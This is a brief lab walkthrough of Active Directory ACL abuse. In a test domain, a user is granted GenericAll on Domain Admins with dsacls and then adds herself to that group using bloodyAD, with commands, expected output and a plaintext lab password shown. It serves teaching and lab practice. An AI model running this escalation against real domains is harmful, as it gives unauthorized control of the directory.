# ACL Abuse

ACL = Access Control List. Every object in AD (user, group, computer, GPO...) has one. It's just the list of "who can do what to this object."
"abusing ACL" means: some account has a permission on another object it shouldn't really have — like GenericAll, GenericWrite, WriteOwner, ForceChangePassword... and you use that permission to take over that object.

## How it works
Every object in AD has an ACL, a list of who can do what to it. Sometimes an account ends up with a permission it should not have, like GenericAll on a group. That permission can be used to take over the object. In this case a low priv user gets GenericAll on Domain Admins and uses it to add herself to the group.

## Setup (on DC, as Domain Admin)
Grant the user GenericAll on Domain Admins.

```bash
dsacls "CN=Domain Admins,CN=Users,DC=ad-lab,DC=local" /G "AD-LAB\Sima Arusi:GA"
```

Expected output:
```
The command completed successfully
```

Check it landed.

```bash
dsacls "CN=Domain Admins,CN=Users,DC=ad-lab,DC=local" | Select-String "Sima"
```

Expected output:
```
Allow AD-LAB\Sima Arusi          FULL CONTROL
```

Note: Domain Admins is a protected group. AdminSDHolder (SDProp) can strip this ACE back out on its own schedule. If the check above comes back empty, reapply the grant and move fast to the next step.

## Abuse (on Kali, as the user)
Tool used: bloodyAD
Run this FAST:

```bash
bloodyAD -d ad-lab.local -u "Sima Arusi" -p 'Passw0rd123!' -H 192.168.56.10 add groupMember "Domain Admins" "Sima Arusi"
```

Expected output:
```
[+] Sima Arusi added to Domain Admins
```

## Verify (on DC, as Domain Admin)
Do not trust the attack tool output, check AD directly.

```bash
Get-ADGroupMember -Identity "Domain Admins" | Select Name,SamAccountName
```

Expected output:
```
Name            SamAccountName
----            --------------
Administrator   {}
Sima Arusi      {}
```

Sima Arusi now shows up as a member of Domain Admins.